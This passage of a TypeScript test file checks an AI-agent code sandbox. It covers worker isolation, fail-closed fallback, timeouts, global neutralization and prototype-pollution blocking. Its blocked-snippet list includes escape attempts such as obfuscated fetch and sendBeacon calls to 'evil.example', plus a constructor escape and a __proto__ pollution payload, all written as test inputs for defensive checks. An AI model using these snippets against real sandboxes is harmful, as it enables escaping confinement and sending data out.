    attachSandboxWorkerHost(workerScope);

    return {
      postMessage(msg) {
        queueMicrotask(() => {
          for (const fn of workerSideListeners) {
            fn({ data: structuredClone(msg) });
          }
        });
      },
      terminate() {
        terminatedCleanRun = true;
      },
      addEventListener(type: string, listener: (...args: never[]) => void) {
        if (type === 'message') {
          hostSideListeners.push(
            listener as unknown as (event: { data: SandboxWorkerToHostMessage }) => void,
          );
        }
      },
    };
  };

  const workerRes = await executeAgentSandbox({
    ctx,
    timeoutCpuMs: 100,
    workerFactory: createConnectedPair,
    batchMarketQuotes: async slugs => {
      await new Promise(resolve => setTimeout(resolve, 140));
      return Object.fromEntries(slugs.map(s => [s, { median: 62 }]));
    },
    code: `
      const summary = tenno.accountSummary();
      const quotes = await tenno.market.batchQuotes(['wisp_prime_set']);
      return { aya: summary.aya, quote: quotes.wisp_prime_set };
    `,
  });

  assert.equal(workerRes.ok, true);
  assert.equal(terminatedCleanRun, true);
  assert.deepEqual(workerRes.value, {
    aya: 19,
    quote: { median: 62 },
  });

  let terminatedHungWorker = false;
  const hungRes = await executeAgentSandbox({
    ctx,
    timeoutCpuMs: 40,
    workerFactory: () => ({
      postMessage() {
        // Simulate synchronous infinite loop inside worker that never replies.
      },
      terminate() {
        terminatedHungWorker = true;
      },
      addEventListener() {},
    }),
    code: `while (true) {}`,
  });

  assert.equal(hungRes.ok, false);
  assert.equal(terminatedHungWorker, true);
  assert.equal(hungRes.error?.name, 'SandboxTimeoutError');

  const directApi = createSameSourceSandboxApi(ctx);
  assert.equal(directApi.tenno.sdkVersion, '1.0');
});

test('P0-1: browser/WebView fallback fails closed when Worker isolation is unavailable or fails', async () => {
  const ctx = buildRichTestContext();
  const prevWindow = (globalThis as { window?: unknown }).window;
  const prevWorker = (globalThis as { Worker?: unknown }).Worker;

  let tauriSecretTouched = false;
  const fakeWebViewWindow = {
    __TAURI__: {
      core: {
        invoke: () => {
          tauriSecretTouched = true;
        },
      },
    },
  };

  Object.defineProperty(globalThis, 'window', {
    value: fakeWebViewWindow,
    configurable: true,
    writable: true,
  });
  Object.defineProperty(globalThis, 'Worker', {
    value: undefined,
    configurable: true,
    writable: true,
  });

  try {
    const noWorkerRes = await executeAgentSandbox({
      ctx,
      code: 'return { ok: 1 };',
    });
    assert.equal(noWorkerRes.ok, false);
    assert.equal(noWorkerRes.error?.name, 'SandboxIsolationUnavailableError');

    Object.defineProperty(globalThis, 'Worker', {
      value: class BrokenWorker {
        constructor() {
          throw new Error('CSP blocked Worker creation');
        }
      },
      configurable: true,
      writable: true,
    });

    const brokenWorkerRes = await executeAgentSandbox({
      ctx,
      code: 'return { ok: 1 };',
    });
    assert.equal(brokenWorkerRes.ok, false);
    assert.equal(brokenWorkerRes.error?.name, 'SandboxIsolationUnavailableError');

    const preferInProcessRes = await executeAgentSandbox({
      ctx,
      preferInProcess: true,
      code: 'return { ok: 1 };',
    });
    assert.equal(preferInProcessRes.ok, false);
    assert.equal(preferInProcessRes.error?.name, 'SandboxIsolationUnavailableError');

    const directLocalRes = await evaluateSandboxLocally({
      ctx,
      code: 'return { ok: 1 };',
    });
    assert.equal(directLocalRes.ok, false);
    assert.equal(directLocalRes.error?.name, 'SandboxIsolationUnavailableError');

    const sandboxDesc = AGENT_NATIVE_CAPABILITY_DESCRIPTORS.find(d => d.toolName === 'sandbox_exec')!;
    const capRes = await sandboxDesc.execute!(
      { assistantCtx: ctx, lang: 'en', en: true },
      { purpose: 'webview fail closed check', code: 'return { ok: 1 };' },
    );
    assert.equal(capRes.fullResult.ok, false);
    assert.match(String((capRes.fullResult as { error?: string }).error ?? ''), /SandboxIsolationUnavailableError/);

    const lightweightExec = createLightweightSandboxExecutor();
    const lightweightRes = await lightweightExec({
      code: 'return { ok: 1 };',
      args: {},
      environment: 'live_context',
    });
    assert.equal(lightweightRes.ok, false);
    assert.equal(lightweightRes.error?.name, 'SandboxIsolationUnavailableError');
    assert.equal(tauriSecretTouched, false);
  } finally {
    if (prevWindow === undefined) {
      delete (globalThis as { window?: unknown }).window;
    } else {
      Object.defineProperty(globalThis, 'window', {
        value: prevWindow,
        configurable: true,
        writable: true,
      });
    }
    if (prevWorker === undefined) {
      delete (globalThis as { Worker?: unknown }).Worker;
    } else {
      Object.defineProperty(globalThis, 'Worker', {
        value: prevWorker,
        configurable: true,
        writable: true,
      });
    }
  }
});

test('P0-1: deepCloneValue and normalizeSandboxReturnValue block __proto__, constructor, and prototype pollution', () => {
  const maliciousPayload = JSON.parse(
    '{"__proto__":{"pollutedClone":true},"constructor":{"prototype":{"pollutedCtor":true}},"prototype":{"pollutedProto":true},"nested":{"__proto__":{"pollutedNested":true},"safe":7},"ok":true}',
  ) as Record<string, unknown>;

  const cloned = deepCloneValue(maliciousPayload) as Record<string, unknown>;
  assert.equal(({} as Record<string, unknown>).pollutedClone, undefined);
  assert.equal(({} as Record<string, unknown>).pollutedCtor, undefined);
  assert.equal(({} as Record<string, unknown>).pollutedProto, undefined);
  assert.equal(({} as Record<string, unknown>).pollutedNested, undefined);
  assert.equal(Object.prototype.hasOwnProperty.call(cloned, '__proto__'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(cloned, 'constructor'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(cloned, 'prototype'), false);
  assert.equal(cloned.ok, true);
  assert.deepEqual(cloned.nested, { safe: 7 });

  const normalized = normalizeSandboxReturnValue(maliciousPayload) as Record<string, unknown>;
  assert.equal(({} as Record<string, unknown>).pollutedClone, undefined);
  assert.equal(Object.prototype.hasOwnProperty.call(normalized, '__proto__'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(normalized, 'constructor'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(normalized, 'prototype'), false);
  assert.equal(normalized.ok, true);
  assert.deepEqual(normalized.nested, { safe: 7 });

  const maliciousMap = new Map<string, unknown>([
    ['__proto__', { pollutedMap: true }],
    ['constructor', { bad: true }],
    ['prototype', { bad: true }],
    ['safeKey', 99],
  ]);
  const normalizedMap = normalizeSandboxReturnValue(maliciousMap) as Record<string, unknown>;
  assert.equal(({} as Record<string, unknown>).pollutedMap, undefined);
  assert.equal(Object.prototype.hasOwnProperty.call(normalizedMap, '__proto__'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(normalizedMap, 'constructor'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(normalizedMap, 'prototype'), false);
  assert.deepEqual(normalizedMap, { safeKey: 99 });
});

test('P0-1: Worker confinement and static analyzer block Worker, Blob, URL, navigator, BroadcastChannel, globalThis, and constructor escapes', async () => {
  const ctx = buildRichTestContext();

  const blockedStaticSnippets = [
    `return new Worker(URL.createObjectURL(new Blob(['postMessage(1)'])));`,
    `return new SharedWorker('x.js');`,
    `return new BroadcastChannel('leak');`,
    `return globalThis['fe' + 'tch']('https://evil.example');`,
    `return self['fe' + 'tch']('https://evil.example');`,
    `return Reflect.get(tenno, 'datasets');`,
    `return new Proxy({}, {});`,
    `return navigator.sendBeacon('https://evil.example', 'x');`,
    `return caches.open('c');`,
    `return new SharedArrayBuffer(8);`,
    `return Atomics.load(new Int32Array(1), 0);`,
    `return WebAssembly.compile(new Uint8Array());`,
    `return ({})['constructor'];`,
    `return ({}).__proto__;`,
  ];

  for (const snippet of blockedStaticSnippets) {
    const check = inspectSandboxCodeSafety(snippet);
    assert.equal(check.ok, false, `Expected static block for: ${snippet}`);
  }

  const safeStringLiteralSnippet = `
    const note = "Inspect Wiki URL and self check for Worker Blob Proxy Reflect";
    return { note, mr: tenno.accountSummary().masteryRank };
  `;
  assert.equal(inspectSandboxCodeSafety(safeStringLiteralSnippet).ok, true);

  const syntheticScope: Record<string, unknown> = {
    fetch: () => Promise.resolve(),
    XMLHttpRequest: function FakeXhr() {},
    WebSocket: function FakeWs() {},
    EventSource: function FakeEs() {},
    importScripts: () => {},
    Worker: function FakeWorker() {},
    SharedWorker: function FakeSharedWorker() {},
    Blob: function FakeBlob() {},
    URL: function FakeUrl() {},
    webkitURL: function FakeWebkitUrl() {},
    BroadcastChannel: function FakeBc() {},
    postMessage: () => {},
    close: () => {},
    eval: () => {},
    Function: function FakeFn() {},
    SharedArrayBuffer: function FakeSab() {},
    navigator: { sendBeacon: () => true },
    caches: { open: () => Promise.resolve() },
    indexedDB: { open: () => ({}) },
    performance: { now: () => 1 },
    Atomics: {},
    WebAssembly: {},
    globalThis: {},
    self: {},
    window: {},
    parent: {},
    top: {},
    frames: {},
    location: { href: 'https://app.local' },
    origin: 'https://app.local',
  };
  neutralizeWorkerScopeGlobals(syntheticScope);

  for (const callableKey of [
    'fetch',
    'XMLHttpRequest',
    'WebSocket',
    'EventSource',
    'importScripts',
    'Worker',
    'SharedWorker',
    'Blob',
    'URL',
    'webkitURL',
    'BroadcastChannel',
    'postMessage',
    'close',
    'eval',
    'Function',
    'SharedArrayBuffer',
  ]) {
    assert.throws(() => {
      (syntheticScope[callableKey] as () => void)();
    }, /disabled inside Ordis Sandbox Worker/, `Expected ${callableKey} to throw`);
  }

  for (const objKey of [
    'navigator',
    'caches',
    'indexedDB',
    'performance',
    'Atomics',
    'WebAssembly',
    'globalThis',
    'self',
    'window',
    'parent',
    'top',
    'frames',
    'location',
    'origin',
  ]) {
    assert.equal(syntheticScope[objKey], undefined, `Expected ${objKey} to be neutralized to undefined`);
  }

  // Verify attachSandboxWorkerHost captures private _postMessage before neutralizing scope.postMessage
  let deliveredResult: SandboxWorkerToHostMessage | null = null;
  let capturedListener: ((event: { data: SandboxHostToWorkerMessage }) => void) | null = null;
  const workerScope: SandboxWorkerScopeLike = {
    postMessage(msg) {
      deliveredResult = msg;
    },
    addEventListener(type, listener) {
      if (type === 'message') capturedListener = listener;
    },
  };
  attachSandboxWorkerHost(workerScope);
  assert.throws(() => {
    workerScope.postMessage({
      kind: 'sandbox_result',
      runId: 'spoof',
      result: { ok: true, value: 'pwn', trace: createSameSourceSandboxApi(ctx).getTraceSnapshot({ executedCode: '', cpuDurationMs: 0, totalDurationMs: 0 }) },
    });
  }, /disabled inside Ordis Sandbox Worker/);

  assert.ok(capturedListener);
  (capturedListener as (event: { data: SandboxHostToWorkerMessage }) => void)({
    data: {
      kind: 'sandbox_run',
      runId: 'run-priv-pm',
      code: 'return { ok: true };',
      ctx,
    },
  });
  await new Promise(resolve => setTimeout(resolve, 25));
  assert.ok(deliveredResult);
  assert.equal((deliveredResult as SandboxWorkerToHostMessage).kind, 'sandbox_result');

  // Verify Node VM runtime blocks obfuscated constructor escape and hides host globals
  const vmConfinementRes = await executeAgentSandbox({
    ctx,
    code: `
      const k = 'con' + 'structor';
      let ctorEscaped = false;
      try {
        const fn = ({})[k][k]('return 1');
        fn();
        ctorEscaped = true;
      } catch {}
      let sdkEscaped = false;
      try {
        const fn = tenno.accountSummary[k]('return 1');
        fn();
        sdkEscaped = true;
      } catch {}
      const strictThis = (function () { return this; })();
      return {
        ctorEscaped,
        sdkEscaped,
        strictThisIsUndefined: strictThis === undefined,
        hasProcess: typeof process !== 'undefined',
        hasBuffer: typeof Buffer !== 'undefined',
        hasRequire: typeof require !== 'undefined',
      };
    `,
  });
  assert.equal(vmConfinementRes.ok, true, vmConfinementRes.error?.message);
  assert.deepEqual(vmConfinementRes.value, {
    ctorEscaped: false,
    sdkEscaped: false,
    strictThisIsUndefined: true,
    hasProcess: false,
    hasBuffer: false,
    hasRequire: false,
  });
});

test('RFC-AI-1: sandbox neutralizes timer globals and MessageChannel in worker scope and local VM', async () => {
  const ctx = buildRichTestContext();
  const syntheticScope: Record<string, unknown> = {
    setTimeout: () => 1,
    setInterval: () => 2,
    clearTimeout: () => {},
    clearInterval: () => {},
    MessageChannel: function FakeMessageChannel() {},
  };
  neutralizeWorkerScopeGlobals(syntheticScope);

  for (const key of ['setTimeout', 'setInterval', 'clearTimeout', 'clearInterval', 'MessageChannel']) {
    assert.throws(
      () => (syntheticScope[key] as () => void)(),
      /disabled inside Ordis Sandbox Worker/,
      `Expected ${key} to throw after neutralizeWorkerScopeGlobals`,
    );
  }

  const localRes = await executeAgentSandbox({
    ctx,
    code: `
      return {
        setTimeoutType: typeof setTimeout,
        setIntervalType: typeof setInterval,
        clearTimeoutType: typeof clearTimeout,
        clearIntervalType: typeof clearInterval,
        messageChannelType: typeof MessageChannel,
      };
    `,
  });
  assert.equal(localRes.ok, true, localRes.error?.message);
  assert.deepEqual(localRes.value, {
    setTimeoutType: 'undefined',
    setIntervalType: 'undefined',
    clearTimeoutType: 'undefined',
    clearIntervalType: 'undefined',
    messageChannelType: 'undefined',
  });
});

test('RFC-AI-1: abortSignal, per-RPC lease, and total wall ceiling terminate hung sandbox Worker and market quotes RPC', async () => {
  const ctx = buildRichTestContext();

  // 1. AbortSignal immediately terminates a hung Worker
  let abortTerminated = 0;
  const abortCtrl = new AbortController();
  const abortWorkerFactory = (): SandboxWorkerClientLike => ({
    postMessage() {},
    addEventListener() {},
    removeEventListener() {},
    terminate() {
      abortTerminated += 1;
    },
  });
  const abortStart = Date.now();
  setTimeout(() => abortCtrl.abort(), 25);
  const abortRes = await executeAgentSandbox({
    ctx,
    code: 'return { never: true };',
    workerFactory: abortWorkerFactory,
    abortSignal: abortCtrl.signal,
    timeoutCpuMs: 5_000,
    rpcTimeoutMs: 5_000,
    maxWallTimeoutMs: 10_000,
  });
  assert.equal(abortRes.ok, false);
  assert.equal(abortRes.error?.name, 'AbortError');
  assert.equal(abortTerminated, 1);
  assert.ok(Date.now() - abortStart < 500, 'Aborted sandbox must settle quickly');

  // 2. Bounded per-RPC lease terminates Worker even when host RPC never resolves
  let rpcTerminated = 0;
  const rpcWorkerFactory = (): SandboxWorkerClientLike => {
    let onMsg: ((ev: { data: SandboxWorkerToHostMessage }) => void) | null = null;
    return {
      addEventListener(type, listener) {
        if (type === 'message') {
          onMsg = listener as (ev: { data: SandboxWorkerToHostMessage }) => void;
        }
      },
      removeEventListener() {},
      postMessage(msg) {
        if (msg.kind === 'sandbox_run') {
          setTimeout(() => {
            onMsg?.({
              data: {
                kind: 'sandbox_rpc_request',
                runId: msg.runId,
                callId: 'rpc-hang-1',
                method: 'market.batchQuotes',
                slugs: ['wisp_prime_set'],
              },
            });
          }, 5);
        }
      },
      terminate() {
        rpcTerminated += 1;
      },
    };
  };
  let rpcCallSignalAborted = false;
  const rpcStart = Date.now();
  const rpcTimeoutRes = await executeAgentSandbox({
    ctx,
    code: 'return await tenno.market.batchQuotes(["wisp_prime_set"]);',
    workerFactory: rpcWorkerFactory,
    batchMarketQuotes: (_slugs, signal) =>
      new Promise(() => {
        signal?.addEventListener('abort', () => {
          rpcCallSignalAborted = true;
        });
      }),
    timeoutCpuMs: 500,
    rpcTimeoutMs: 65,
    maxWallTimeoutMs: 5_000,
  });
  assert.equal(rpcTimeoutRes.ok, false);
  assert.equal(rpcTimeoutRes.error?.name, 'SandboxTimeoutError');
  assert.match(rpcTimeoutRes.error?.message ?? '', /wall-clock lease/);
  assert.equal(rpcTerminated, 1);
  assert.equal(rpcCallSignalAborted, true);
  assert.ok(Date.now() - rpcStart < 600, 'Per-RPC lease must terminate hung Worker promptly');

  // 3. Total wall-clock ceiling terminates Worker looping short RPCs
  let wallTerminated = 0;
  const wallWorkerFactory = (): SandboxWorkerClientLike => {
    let onMsg: ((ev: { data: SandboxWorkerToHostMessage }) => void) | null = null;
    let rpcSeq = 0;
    let activeRunId = '';
    const fireRpc = () => {
      rpcSeq += 1;
      onMsg?.({
        data: {
          kind: 'sandbox_rpc_request',
          runId: activeRunId,
          callId: `rpc-loop-${rpcSeq}`,
          method: 'market.batchQuotes',
          slugs: ['wisp_prime_set'],
        },
      });
    };
    return {
      addEventListener(type, listener) {
        if (type === 'message') {
          onMsg = listener as (ev: { data: SandboxWorkerToHostMessage }) => void;
        }
      },
      removeEventListener() {},
      postMessage(msg) {
        if (msg.kind === 'sandbox_run') {
          activeRunId = msg.runId;
          setTimeout(fireRpc, 5);
        } else if (msg.kind === 'sandbox_rpc_response' && wallTerminated === 0) {
          setTimeout(fireRpc, 10);
        }
      },
      terminate() {
        wallTerminated += 1;
      },
    };
  };
  const wallRes = await executeAgentSandbox({
    ctx,
    code: 'return { loop: true };',
    workerFactory: wallWorkerFactory,
    batchMarketQuotes: async () => {
      await new Promise(resolve => setTimeout(resolve, 25));
      return { wisp_prime_set: { sellMin: 55 } };
    },
    timeoutCpuMs: 500,
    rpcTimeoutMs: 200,
    maxWallTimeoutMs: 110,
  });
  assert.equal(wallRes.ok, false);
  assert.equal(wallRes.error?.name, 'SandboxTimeoutError');
  assert.match(wallRes.error?.message ?? '', /wall-clock ceiling/);
  assert.equal(wallTerminated, 1);

  // 4. buildBatchMarketQuotesAdapter aborts hung getBook via abortSignal and bounds it via rpcTimeoutMs
  const adapterAbortCtrl = new AbortController();
  const hungAdapter = buildBatchMarketQuotesAdapter(
    ctx,
    {
      market: {
        getSession: async () => ({
          signedIn: true,
          ingameName: 'Tenno',
          platform: 'pc',
          status: 'ingame',
          crossplay: true,
        }),
        getBook: () => new Promise(() => {}),
      },
    },
    { rpcTimeoutMs: 70 },
  );
  setTimeout(() => adapterAbortCtrl.abort(), 20);
  await assert.rejects(
    () => hungAdapter(['wisp_prime_set'], adapterAbortCtrl.signal),
    (err: unknown) => err instanceof Error && err.name === 'AbortError',
  );

  const boundedStart = Date.now();
  const boundedOut = await hungAdapter(['wisp_prime_set']);
  assert.ok(Date.now() - boundedStart < 400, 'Hung getBook must settle within rpcTimeoutMs bound');
  assert.equal((boundedOut.wisp_prime_set as { slug?: string }).slug, 'wisp_prime_set');
  assert.equal((boundedOut.wisp_prime_set as { lowestIngameSell?: unknown }).lowestIngameSell, undefined);
});

test('RFC-AI-1: evaluateSandboxLocally keeps CPU paused and enforces bounded RPC lease across concurrent Promise.all RPCs', async () => {
  const ctx = buildRichTestContext();

  // Case 1: Two staggered concurrent RPCs (20ms and 180ms) with timeoutCpuMs: 100 must succeed without false CPU timeout
  const staggeredRes = await evaluateSandboxLocally({
    ctx,
    code: `
      const [fast, slow] = await Promise.all([
        tenno.market.batchQuotes(['wisp_prime_set']),
        tenno.market.batchQuotes(['saryn_prime_set']),
      ]);
      return { fast, slow };
    `,
    batchMarketQuotes: async slugs => {
      const slug = slugs[0];
      const delayMs = slug === 'wisp_prime_set' ? 20 : 180;
      await new Promise(resolve => setTimeout(resolve, delayMs));
      return { [slug]: { sellMin: slug === 'wisp_prime_set' ? 55 : 135 } };
    },
    timeoutCpuMs: 100,
    rpcTimeoutMs: 600,
    maxWallTimeoutMs: 2_000,
  });
  assert.equal(staggeredRes.ok, true, staggeredRes.error?.message);
  assert.deepEqual(staggeredRes.value, {
    fast: { wisp_prime_set: { sellMin: 55 } },
    slow: { saryn_prime_set: { sellMin: 135 } },
  });
  assert.ok(
    staggeredRes.trace.cpuDurationMs < 100,
    `Expected cpuDurationMs < 100 after concurrent RPC wait exclusion, got ${staggeredRes.trace.cpuDurationMs}`,
  );
  assert.ok(
    staggeredRes.trace.totalDurationMs >= 160,
    `Expected totalDurationMs >= 160ms, got ${staggeredRes.trace.totalDurationMs}`,
  );

  // Case 2: One fast RPC (20ms) + one hung RPC with timeoutCpuMs > rpcTimeoutMs must still fire bounded rpcLeaseTimer
  let hungAborted = false;
  const leaseStart = Date.now();
  const hungConcurrentRes = await evaluateSandboxLocally({
    ctx,
    code: `
      return await Promise.all([
        tenno.market.batchQuotes(['wisp_prime_set']),
        tenno.market.batchQuotes(['saryn_prime_set']),
      ]);
    `,
    batchMarketQuotes: (slugs, signal) => {
      const slug = slugs[0];
      if (slug === 'wisp_prime_set') {
        return new Promise(resolve =>
          setTimeout(() => resolve({ wisp_prime_set: { sellMin: 55 } }), 20),
        );
      }
      return new Promise(() => {
        signal?.addEventListener('abort', () => {
          hungAborted = true;
        });
      });
    },
    timeoutCpuMs: 1_000,
    rpcTimeoutMs: 90,
    maxWallTimeoutMs: 2_000,
  });
  assert.equal(hungConcurrentRes.ok, false);
  assert.equal(hungConcurrentRes.error?.name, 'SandboxTimeoutError');
  assert.match(hungConcurrentRes.error?.message ?? '', /wall-clock lease/);
  assert.equal(hungAborted, true, 'Remaining in-flight RPC must be aborted when lease expires');
  assert.ok(Date.now() - leaseStart < 500, 'Bounded RPC lease must settle promptly even after sibling RPC completed');
});
